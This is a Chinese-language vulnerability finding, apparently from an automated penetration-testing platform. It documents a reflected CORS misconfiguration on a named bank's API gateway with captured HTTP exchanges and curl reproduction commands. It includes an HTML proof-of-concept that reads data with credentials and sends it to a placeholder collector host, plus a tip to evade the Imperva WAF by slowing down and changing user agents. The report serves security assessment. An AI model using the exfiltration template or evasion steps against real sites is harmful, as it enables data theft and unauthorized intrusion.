# Iberfabric / odiseo PWA API 网关 CORS 反射型配置错误

## 结论一句话
网关对任意 Origin 原样回显 `Access-Control-Allow-Origin` 且 `Access-Control-Allow-Credentials: true`，
预检同样放行（含 `authorization` / `content-type` 头）；覆盖 GET 200、POST 200/500、GET 401 与 OPTIONS 204，
属网关层统一配置缺陷而非单路由问题。
当前该网关对 v2 数据接口以 `Authorization: Bearer` 鉴权（token 存 storage、Angular `withCredentials` 默认 false），
浏览器侧无法自动附加该凭据，直接可利用性受限（low）；但匿名响应（含邮箱存在性提示）已可被任意站点读取，
且任何未来改用 Cookie 会话鉴权的路由会立刻升级为跨域带凭证读取。

## 证据报文

### 0) 对照组：不带 Origin 时是通配
```
GET /.../v1/api/v2/gidoc/configuracion HTTP/1.1
Host: <GATEWAY_HOST>
```
```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
（无 Allow-Credentials）
```

### 1) 简单请求：任意 Origin 反射 + 允许凭证
```
GET /omnicanalidad/canales/odiseo/pwa/apigateway/v1/api/v2/gidoc/configuracion HTTP/1.1
Host: <GATEWAY_HOST>
Origin: https://evil.example
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```
```
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: https://evil.example
Vary: Origin
Content-Type: application/json      (2210B 业务配置 JSON)
```

### 2) POST 型业务接口同样反射（连业务错误体都可被跨站读取）
```
POST /omnicanalidad/canales/odiseo/pwa/apigateway/v1/api/v2/authorize HTTP/1.1
Host: <GATEWAY_HOST>
Origin: https://evil.example
Content-Type: application/json

{"otp":"123456","email":"<ATTACKER_MAIL>","idClient":"<CLIENT_ID>","authorizationFlow":1}
```
```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true

{"status":1,"message":" Email de usuario no existente","result":null}
```
同 Origin 下 `POST /v2/otp` 返回 500，但响应头仍带完整 CORS 头 —— 说明 CORS 头由网关统一注入，
与业务状态码无关，错误响应同样可被跨站读取。

### 3) 受保护路由的 401 也带 CORS 头（可跨站探测资源存在性）
```
GET /.../v1/api/v2/documento/<BASE64_ID> HTTP/1.1
Host: <GATEWAY_HOST>
Origin: https://evil.example
```
```
HTTP/1.1 401 Unauthorized
Access-Control-Allow-Origin: https://evil.example
Access-Control-Allow-Credentials: true
```

### 4) 预检：受保护端点与凭据头同样放行
```
OPTIONS /omnicanalidad/canales/odiseo/pwa/apigateway/v1/api/v2/documento/<BASE64_ID> HTTP/1.1
Host: <GATEWAY_HOST>
Origin: https://evil.example
Access-Control-Request-Method: GET
Access-Control-Request-Headers: authorization
```
```
HTTP/1.1 204 No Content
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: GET
Access-Control-Allow-Headers: authorization
Access-Control-Allow-Origin: https://evil.example
```
`OPTIONS /v2/authorize`（ACRM: POST, ACRH: content-type）同样 204 + 反射 Origin + `Allow-Methods: POST` +
`Allow-Headers: content-type`。三个预检（authorize/otp/documento）行为一致。

## 复现命令（curl，可整段粘贴）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
GW='https://<GATEWAY_HOST>/omnicanalidad/canales/odiseo/pwa/apigateway/v1/api/v2'
O='https://evil.example'

# 0) 基线对照：不带 Origin
curl -sk --noproxy '*' -D - -o /dev/null -H "User-Agent: $UA" "$GW/gidoc/configuracion"

# 1) 反射 + 允许凭证
curl -sk --noproxy '*' -D - -o /dev/null -H "Origin: $O" -H "User-Agent: $UA" \
  "$GW/gidoc/configuracion"

# 2) POST 型接口
curl -sk --noproxy '*' -D - -H "Origin: $O" -H 'Content-Type: application/json' \
  -d '{"otp":"123456","email":"<ATTACKER_MAIL>","idClient":"<CLIENT_ID>","authorizationFlow":1}' \
  "$GW/authorize"

# 3) 预检（凭据头）
curl -sk --noproxy '*' -D - -o /dev/null -X OPTIONS \
  -H "Origin: $O" -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization' -H "User-Agent: $UA" \
  "$GW/documento/<BASE64_ID>"
```

## 判据
| 现象 | 判定 |
|---|---|
| 带 Origin 时 `Allow-Origin` 回显我方 Origin + `Allow-Credentials: true` | 命中（反射型 CORS 配置错误） |
| 不带 Origin 时 `Allow-Origin: *`、带 Origin 时改成回显 | 按 Origin 分支处理，同样是反射型缺陷（且 `*` 场景无凭证） |
| GET/POST/401/OPTIONS 均带同一套头 | 缺陷在网关统一中间件，按网关级记录 |
| `Allow-Origin: *` 且无 `Allow-Credentials` | 非本缺陷 |
| 仅回显自家白名单域 | 需测前后缀 / `null` Origin 绕过 |
| 返回 challenge / 403 HTML | Imperva 拦截，非阴性，降速换 UA 重放 |

## 可利用性判定（定级关键）
- 受保护端点试「仅 Cookie、不带 Authorization」→ 200 且返回数据 ⇒ 可构造跨域带凭证读取 PoC，定 high。
- 全部入口依赖 `Authorization: Bearer`（本例）⇒ 浏览器脚本无法自动附加该头，CORS 不能单独形成越权读取，
  仅记为配置缺陷，定 low。判定依据需落到前端代码：token 存 storage、Angular `withCredentials` 默认 false。
- 仍需在报告里点明两点既有影响：① 匿名响应（邮箱/账号存在性提示、业务配置 JSON、错误信息）可被任意第三方站点读取；
  ② 该网关任一未来改用 Cookie 会话鉴权的路由会立即具备跨站读数据能力。

## 跨域带凭证 PoC 模板（仅在存在 Cookie 会话时使用）
```html
<script>
fetch('https://<GATEWAY_HOST>/omnicanalidad/canales/odiseo/pwa/apigateway/v1/api/v2/<PATH>',
      {credentials: 'include'})
  .then(r => r.text())
  .then(t => fetch('https://<COLLECTOR>/c?d=' + encodeURIComponent(t)));
</script>
```

## 本环境实测记录
- 目标：ebe.ibercaja.es（Imperva 前置，X-Iinfo NNNN 全程未触发拦截）
- 验证一：2026-11-08 17:03–17:07 UTC，平台出口直连，正常 Chrome UA、低速；
  公开端点 200 + 完整 CORS 头，受保护端点预检 204 + 完整 CORS 头
- 验证二：2026-11-14，执行机直连无代理、请求间隔 3s；补齐 POST/otp 500、POST/authorize 200、
  GET documento 401、三个 OPTIONS 204 与 Allow-Headers 放行；报文落 /opt/artex/data/tasks/7/i57228/
- 鉴权形态：Authorization Bearer 为主（token 在 storage，withCredentials=false）⇒ 定级 low